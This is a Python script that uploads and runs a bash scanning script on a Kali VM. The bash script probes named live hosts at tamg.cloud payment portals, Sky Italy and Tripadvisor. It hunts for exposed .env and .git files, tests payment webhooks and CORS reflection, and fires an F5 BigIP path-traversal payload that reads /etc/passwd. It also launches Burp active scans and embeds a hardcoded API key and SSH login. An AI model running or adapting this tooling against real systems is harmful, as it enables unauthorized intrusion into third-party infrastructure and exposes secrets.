#!/usr/bin/env python3
"""Upload test script to Kali and execute there to avoid SSH timeouts."""
import paramiko
import json
import time
import os

KALI_SCRIPT = r'''#!/bin/bash
# Targeted vulnerability testing script — runs directly on Kali
# Avoids SSH timeout issues by running locally

UA="Mozilla/5.0 (bugcrowd-agenticscanner/1.0; +security-research)"
SKY="X-Bug-Bounty:agenticscanner"
RESULTS="/tmp/scan_findings.jsonl"
echo -n "" > $RESULTS

add_finding() {
    local sev="$1" type="$2" url="$3" evidence="$4" target="$5"
    echo "{\"severity\":\"$sev\",\"type\":\"$type\",\"url\":\"$url\",\"target\":\"$target\"}" >> /tmp/scan_findings.jsonl
    echo "  [FINDING] [$sev] $type: $url"
}

echo "================================================"
echo "  RUNNING ON KALI $(date)"
echo "================================================"

# ═══════════ TEST 1: TAMG.CLOUD PORTALS ═══════════
echo ""
echo "[TEST 1] tamg.cloud Portal Testing"
echo "-----------------------------------"

# All access.* return "Missing Authentication Token" (AWS API Gateway)
# Test if any paths bypass auth
for host in \
    access.graphql-prd.tamg.cloud \
    access.graphql-dev.tamg.cloud \
    access.payments.tamg.cloud \
    access.development.auth.domain.tamg.cloud \
    access.development.personal-data.domain.tamg.cloud \
    access.finance-systems-prd.tamg.cloud \
    access.hotels-booking-platform-prd.tamg.cloud; do
    
    echo "  [*] $host"
    for path in /health /status /api /v1 /graphql /swagger /api-docs /openapi.json /docs /.env /.git/config /actuator /actuator/env /metrics /debug /info; do
        code=$(curl -s -o /dev/null -w '%{http_code}' -H "User-Agent: $UA" --connect-timeout 5 --max-time 8 "https://$host$path" 2>/dev/null)
        if [ "$code" = "200" ] || [ "$code" = "201" ]; then
            body=$(curl -s -H "User-Agent: $UA" --connect-timeout 5 --max-time 8 "https://$host$path" 2>/dev/null | head -c 500)
            echo "    [+] $path -> $code: ${body:0:100}"
            
            if echo "$body" | grep -qi "swagger\|openapi"; then
                add_finding "medium" "api_docs_exposed" "https://$host$path" "$body" "tamg.cloud"
            fi
            if echo "$body" | grep -qi "password\|secret\|credential\|jdbc"; then
                add_finding "critical" "sensitive_data_exposed" "https://$host$path" "$body" "tamg.cloud"
            fi
            if echo "$body" | grep -qi "\[core\]"; then
                add_finding "critical" "git_config_exposed" "https://$host$path" "$body" "tamg.cloud"
            fi
            if echo "$body" | grep -qi "actuator\|spring"; then
                add_finding "high" "spring_actuator" "https://$host$path" "$body" "tamg.cloud"
            fi
            if echo "$body" | grep -qi "__schema\|__typename"; then
                add_finding "high" "graphql_introspection" "https://$host$path" "$body" "tamg.cloud"
            fi
        fi
    done
done

# ═══════════ TEST 2: PAYMENT WEBHOOKS ═══════════
echo ""
echo "[TEST 2] Payment Webhook Testing"
echo "---------------------------------"

for host in \
    accertify-webhook.payments.tamg.cloud \
    adyen-webhook.payments.tamg.cloud \
    braintree-webhook.payments.tamg.cloud \
    checkout-api-dist.payments.tamg.cloud; do
    
    echo "  [*] $host"
    for scheme in https http; do
        url="$scheme://$host"
        code=$(curl -s -o /dev/null -w '%{http_code}' -H "User-Agent: $UA" --connect-timeout 5 --max-time 8 "$url" 2>/dev/null)
        if [ "$code" != "000" ] && [ "$code" != "" ]; then
            echo "    $scheme -> $code"
        fi
        
        # POST test
        resp=$(curl -s -X POST -H "User-Agent: $UA" -H "Content-Type: application/json" \
            -d '{"test":"bugcrowd-research"}' --connect-timeout 5 --max-time 8 "$url" 2>/dev/null | head -c 300)
        if [ -n "$resp" ] && echo "$resp" | grep -qi "error\|stack\|trace\|exception\|internal"; then
            echo "    POST response: $resp"
            add_finding "medium" "verbose_error_webhook" "$url" "$resp" "Tier1-payments"
        fi
    done
done

# ═══════════ TEST 3: SKY ITALY TARGETS ═══════════
echo ""
echo "[TEST 3] Sky Italy High-Value Targets"
echo "--------------------------------------"

# auth.sky.it
echo "  [*] auth.sky.it deep scan..."
for path in /login /register /forgot-password /oauth /oauth/authorize /oauth/token \
    /.well-known/openid-configuration /.well-known/jwks.json \
    /api /api/auth /api/user /graphql /api/graphql \
    /.env /.git/config /debug /health /admin /actuator \
    /robots.txt /sitemap.xml /swagger /api-docs; do
    
    code=$(curl -s -o /dev/null -w '%{http_code}' -H "$SKY" --connect-timeout 5 --max-time 8 "https://auth.sky.it$path" 2>/dev/null)
    if [ "$code" = "200" ] || [ "$code" = "201" ] || [ "$code" = "301" ] || [ "$code" = "302" ]; then
        body=$(curl -s -H "$SKY" --connect-timeout 5 --max-time 8 "https://auth.sky.it$path" 2>/dev/null | head -c 500)
        echo "    auth.sky.it$path -> $code"
        
        if echo "$path" | grep -q "openid" && echo "$body" | grep -qi "issuer"; then
            add_finding "medium" "oidc_config" "https://auth.sky.it$path" "$body" "SkyItaly"
        fi
        if echo "$path" | grep -q ".git" && echo "$body" | grep -qi "\[core\]"; then
            add_finding "critical" "git_exposure" "https://auth.sky.it$path" "$body" "SkyItaly"
        fi
        if echo "$path" | grep -q ".env" && echo "$body" | grep -q "="; then
            add_finding "critical" "env_exposure" "https://auth.sky.it$path" "$body" "SkyItaly"
        fi
    fi
done

# CORS test on Sky Italy
echo "  [*] CORS tests on Sky Italy..."
for host in auth.sky.it www.sky.it skygo.sky.it abbonamento.sky.it; do
    cors=$(curl -sI -H "$SKY" -H "Origin: https://evil-bugcrowd.com" "https://$host" 2>/dev/null | grep -i "access-control")
    if echo "$cors" | grep -qi "evil-bugcrowd.com"; then
        echo "    [!!] CORS reflects origin: $host"
        if echo "$cors" | grep -qi "true"; then
            add_finding "high" "cors_with_credentials" "https://$host" "$cors" "SkyItaly"
        else
            add_finding "medium" "cors_origin_reflection" "https://$host" "$cors" "SkyItaly"
        fi
    fi
done

# skygo.sky.it 
echo "  [*] skygo.sky.it paths..."
for path in /api /api/v1 /graphql /gql /health /status \
    /.well-known/openid-configuration /oauth/token /config /debug; do
    code=$(curl -s -o /dev/null -w '%{http_code}' -H "$SKY" --connect-timeout 5 --max-time 8 "https://skygo.sky.it$path" 2>/dev/null)
    if [ "$code" = "200" ] || [ "$code" = "201" ]; then
        body=$(curl -s -H "$SKY" --connect-timeout 5 --max-time 8 "https://skygo.sky.it$path" 2>/dev/null | head -c 300)
        echo "    skygo.sky.it$path -> $code: ${body:0:100}"
    fi
done

# abbonamento.sky.it (S3)
echo "  [*] abbonamento.sky.it tests..."
for path in / /api /login /graphql /.env /.git/config /robots.txt /swagger /api-docs; do
    code=$(curl -s -o /dev/null -w '%{http_code}' -H "$SKY" --connect-timeout 5 --max-time 8 "https://abbonamento.sky.it$path" 2>/dev/null)
    if [ "$code" = "200" ] || [ "$code" = "201" ]; then
        body=$(curl -s -H "$SKY" --connect-timeout 5 --max-time 8 "https://abbonamento.sky.it$path" 2>/dev/null | head -c 300)
        echo "    abbonamento.sky.it$path -> $code: ${body:0:100}"
    fi
done

# agentinterface.sky.it (F5 BigIP)
echo "  [*] agentinterface.sky.it (F5 BigIP) tests..."
for path in / /tmui/login.jsp /tmui/ /tmui/login.jsp/..%3B/tmui/locallb/workspace/fileRead.jsp?fileName=/etc/passwd /mgmt/tm/util/bash /mgmt/shared/authn/login; do
    code=$(curl -s -o /dev/null -w '%{http_code}' -H "$SKY" --connect-timeout 5 --max-time 8 "https://agentinterface.sky.it$path" 2>/dev/null)
    if [ "$code" != "000" ] && [ "$code" != "" ]; then
        echo "    agentinterface.sky.it$path -> $code"
        if [ "$code" = "200" ]; then
            body=$(curl -s -H "$SKY" --connect-timeout 5 --max-time 8 "https://agentinterface.sky.it$path" 2>/dev/null | head -c 300)
            if echo "$body" | grep -q "root:"; then
                add_finding "critical" "f5_rce" "https://agentinterface.sky.it$path" "$body" "SkyItaly"
            fi
        fi
    fi
done

# adsmanager.sky.it (IIS/ASP.NET)
echo "  [*] adsmanager.sky.it (IIS) tests..."
for path in / /login /admin /api /debug /swagger /elmah.axd /trace.axd /web.config /.env; do
    code=$(curl -sL -o /dev/null -w '%{http_code}' -H "$SKY" --connect-timeout 5 --max-time 8 "https://adsmanager.sky.it$path" 2>/dev/null)
    if [ "$code" = "200" ] || [ "$code" = "201" ]; then
        body=$(curl -sL -H "$SKY" --connect-timeout 5 --max-time 8 "https://adsmanager.sky.it$path" 2>/dev/null | head -c 300)
        echo "    adsmanager.sky.it$path -> $code: ${body:0:100}"
        if echo "$path" | grep -qi "web.config\|elmah\|trace" && [ ${#body} -gt 20 ]; then
            add_finding "high" "sensitive_file_exposed" "https://adsmanager.sky.it$path" "$body" "SkyItaly"
        fi
    fi
done

# ═══════════ TEST 4: APID ENDPOINTS ═══════════
echo ""
echo "[TEST 4] Sky Italy APID API Gateway"
echo "------------------------------------"

for host in agenda.apid.sky.it activities.apid.sky.it address.apid.sky.it address-dev.apid.sky.it; do
    echo "  [*] $host"
    body=$(curl -s -H "$SKY" --connect-timeout 5 --max-time 8 "https://$host" 2>/dev/null | head -c 500)
    echo "    Body: ${body:0:200}"
    
    for path in /api /v1 /graphql /swagger /api-docs /openapi.json /health /docs /.env; do
        code=$(curl -s -o /dev/null -w '%{http_code}' -H "$SKY" --connect-timeout 5 --max-time 8 "https://$host$path" 2>/dev/null)
        if [ "$code" = "200" ] || [ "$code" = "201" ]; then
            ebody=$(curl -s -H "$SKY" --connect-timeout 5 --max-time 8 "https://$host$path" 2>/dev/null | head -c 300)
            echo "    $path -> $code: ${ebody:0:100}"
            if echo "$ebody" | grep -qi "swagger\|openapi"; then
                add_finding "medium" "api_docs_exposed" "https://$host$path" "$ebody" "SkyItaly-APID"
            fi
        fi
    done
done

# ═══════════ TEST 5: TRIPADVISOR SERVICE PLATFORM ═══════════
echo ""
echo "[TEST 5] Tripadvisor Service Platform"
echo "--------------------------------------"

echo "  [*] service.platform.tripadvisor.com"
body=$(curl -s -H "User-Agent: $UA" --connect-timeout 8 --max-time 15 "https://service.platform.tripadvisor.com" 2>/dev/null | head -c 500)
echo "    Body: ${body:0:200}"

for path in /api /v1 /graphql /health /status /swagger /api-docs /.env /.git/config /debug /metrics /actuator; do
    code=$(curl -s -o /dev/null -w '%{http_code}' -H "User-Agent: $UA" --connect-timeout 5 --max-time 8 "https://service.platform.tripadvisor.com$path" 2>/dev/null)
    if [ "$code" = "200" ] || [ "$code" = "201" ]; then
        ebody=$(curl -s -H "User-Agent: $UA" --connect-timeout 5 --max-time 8 "https://service.platform.tripadvisor.com$path" 2>/dev/null | head -c 300)
        echo "    $path -> $code: ${ebody:0:150}"
    fi
done

# Tripadvisor CORS test
echo "  [*] CORS test on tripadvisor API endpoints..."
for host in www.tripadvisor.com api.tripadvisor.com gwapi.tripadvisor.com service.platform.tripadvisor.com; do
    cors=$(curl -sI -H "User-Agent: $UA" -H "Origin: https://evil-bugcrowd.com" "https://$host" 2>/dev/null | grep -i "access-control")
    if echo "$cors" | grep -qi "evil-bugcrowd.com"; then
        echo "    [!!] CORS reflects origin: $host"
        add_finding "medium" "cors_origin_reflection" "https://$host" "$cors" "Tripadvisor"
    fi
done

# API with provided key
echo "  [*] Tripadvisor API testing with provided key..."
apikey="adf6d1b8-0aca-4b0c-a492-50530aadd7aa"
resp=$(curl -s -H "User-Agent: $UA" "https://api.tripadvisor.com/api/partner/2.0/doc?key=$apikey" 2>/dev/null | head -c 500)
echo "    API doc: ${resp:0:200}"

resp=$(curl -s -H "User-Agent: $UA" "https://api.tripadvisor.com/api/partner/2.0/location/search?key=$apikey&searchQuery=test&language=en" 2>/dev/null | head -c 500)
echo "    Location search: ${resp:0:200}"

# ═══════════ TEST 6: BURP SUITE SCANS ═══════════
echo ""
echo "[TEST 6] Launching Burp Suite Scans"
echo "------------------------------------"

for target in "https://auth.sky.it" "https://abbonamento.sky.it" "https://www.tripadvisor.com" "https://service.platform.tripadvisor.com"; do
    echo "  [BURP] $target"
    resp=$(curl -s -X POST 'http://127.0.0.1:1337/v0.1/scan' \
        -H 'Content-Type: application/json' \
        -d "{\"urls\":[\"$target\"],\"scan_configurations\":[{\"type\":\"NamedConfiguration\",\"name\":\"Audit checks - all except time-based detection methods\"}]}" \
        -w '\nHTTP:%{http_code}' 2>&1)
    echo "    Response: ${resp:0:200}"
    sleep 1
done

echo ""
echo "================================================"
echo "  SCAN COMPLETE $(date)"
echo "================================================"
echo ""
echo "Results:"
cat $RESULTS
'''

def main():
    print("[*] Uploading test script to Kali VM...")
    
    c = paramiko.SSHClient()
    c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    c.connect('192.168.1.77', 22, 'kali', 'kali', timeout=10)
    
    # Upload script via SFTP
    sftp = c.open_sftp()
    with sftp.file('/tmp/targeted_scan.sh', 'w') as f:
        f.write(KALI_SCRIPT)
    sftp.close()
    
    # Make executable and run
    print("[*] Executing on Kali VM (this will take several minutes)...")
    _, stdout, stderr = c.exec_command('chmod +x /tmp/targeted_scan.sh && bash /tmp/targeted_scan.sh 2>&1', timeout=900)
    
    # Read output in chunks to avoid timeout
    output = ""
    try:
        for line in stdout:
            line_str = line.strip()
            print(line_str)
            output += line_str + "\n"
    except Exception as e:
        print(f"[!] Read interrupted: {e}")
    
    # Get results file
    try:
        sftp = c.open_sftp()
        with sftp.file('/tmp/scan_findings.jsonl', 'r') as f:
            content = f.read().decode(errors='replace')
        sftp.close()
        
        results = []
        for line in content.strip().split('\n'):
            if line.strip():
                try:
                    results.append(json.loads(line))
                except:
                    pass
        
        # Save locally
        os.makedirs('./reports/targeted', exist_ok=True)
        with open('./reports/targeted/findings.json', 'w') as fp:
            json.dump(results, fp, indent=2)
        
        print(f"\n[+] {len(results)} findings saved to reports/targeted/findings.json")
        for r in results:
            print(f"    [{r.get('severity','?').upper()}] {r.get('type','?')}: {r.get('url','?')[:80]}")
    except Exception as e:
        print(f"[!] Could not retrieve results: {e}")
    
    c.close()
    
    # Save raw output
    with open('./reports/targeted/raw_output.txt', 'w') as fp:
        fp.write(output)

if __name__ == '__main__':
    main()
